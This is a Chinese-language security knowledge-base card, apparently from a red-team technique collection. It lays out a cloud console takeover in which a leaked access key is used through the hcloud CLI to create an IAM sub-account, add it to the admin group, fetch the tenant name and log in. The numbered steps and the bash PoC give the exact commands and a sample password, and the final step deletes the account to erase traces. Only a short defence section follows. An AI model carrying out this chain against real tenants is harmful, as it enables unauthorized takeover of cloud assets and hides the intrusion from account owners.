---
id: cloud-iam-obs-aksk-subaccount-console-takeover
title: 泄露的某云 AKSK 创建 IAM 子账户加入管理组接管控制台
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: iam-privilege-escalation
tags:
- cloud
- iam
- aksk
- console-takeover
severity: critical
confidence: high
status: verified
created: '2026-11-08'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1546
  verified_at: '2026-12-22T17:44:48+08:00'
  notes: 已对照原文全文与图09/11/12/18/19/21核对：AKSK 导入 hcloud CLI 后 KeystoneCreateUser 建子账户、KeystoneListGroups 找管理员组、KeystoneAddUserToGroup 加入、KeystoneListAuthDomains 取租户名、租户名+子账户登录控制台、最后 KeystoneDeleteUser 删除，与原文一致；已按匿名化规则将云厂商名替换为某云并改用中性 id（tags 移除厂商标记），变体与关联中的其他云厂商对比改为泛化表述；原文注该套操作控制台会告警，已在触发条件与变体注明；dedup 仅旧卡自匹配（已删除），其余为其他云厂商 IAM 提权卡（related），非同链；未设 affected_versions；未执行命令。
url: /docs/cloud/cloud-iam/cloud-iam-obs-aksk-subaccount-console-takeover/
draft: false
kb_aliases:
- 某云 AKSK 接管
- IAM 子账户提权接管控制台
---

## 一句话结论

拿到高权限某云 AKSK 后，通过 hcloud CLI 创建 IAM 子账户、将其加入管理员用户组，再用租户名+子账户直接登录某云控制台，实现对整个云租户资产的接管。

## 原理

AKSK 本质是具有 API 调用权限的长期凭证；若其关联账户具备 IAM 管理权限（如拥有创建用户、管理用户组的权限），攻击者可以不走"破解原账户密码"的路径，直接通过 API 派生一个自己掌握密码的子账户并授予管理员组，从而获得与控制台登录等价的持久化访问。控制台登录只需要租户名（KeystoneListAuthDomains 返回的 name）+子账户密码，整个操作完全通过公开 IAM API 完成，属凭证滥用的标准提权链。

## 触发条件

- 泄露的 AKSK 所属账户拥有 IAM 用户管理与用户组管理权限（高权账户）；
- 云账号未对"创建用户/加入管理组"等敏感 IAM 操作设置告警阻断或最小权限约束（原文注：该套操作控制台会告警）。

## 利用步骤

1. 导入 AKSK 到 hcloud CLI；
2. `hcloud IAM KeystoneCreateUser --user.password="..." --user.name="test"` 创建子账户并记录 user_id；
3. `hcloud IAM KeystoneListGroups` 列出用户组，找到管理员组 group_id；
4. `hcloud IAM KeystoneAddUserToGroup --group_id=<组id> --user_id=<子账户id>` 加入管理组；
5. `hcloud IAM KeystoneListAuthDomains` 获取租户名（返回的 name 字段）；
6. 用"租户名+子账户名/密码"登录某云控制台，接管全部云资产；
7. 收尾用 `hcloud IAM KeystoneDeleteUser --user_id=<子账户id>` 删除痕迹。

## PoC

```bash
hcloud IAM KeystoneCreateUser  --user.password="Password@123_" --user.name="test"
hcloud IAM KeystoneListGroups
hcloud IAM KeystoneAddUserToGroup --group_id="组id" --user_id="用户id"
hcloud IAM KeystoneListAuthDomains
# 租户名 + 子账户登录控制台
```

## 变体与关联

- 同类思路适用于其他云厂商的 IAM（创建子用户 + 加入管理员组/绑定管理员策略 + 控制台登录），仅 API 名称不同；
- AKSK 来源常见于 Nacos 配置、代码仓库、对象存储中的配置文件（见凭据收集相关卡）；
- 创建子账户而非直接使用原 AKSK：控制台登录与 API 行为分离，便于以新身份使用（原文注：该套操作控制台会告警）。

## 检测与防御

- 对 IAM CreateUser/AddUserToGroup/Console 登录配置实时告警与审批流；
- AKSK 最小权限化，禁止业务凭证携带 IAM 管理权限；
- 定期轮换 AKSK，启用临时凭证（STS）替代长期 AKSK。
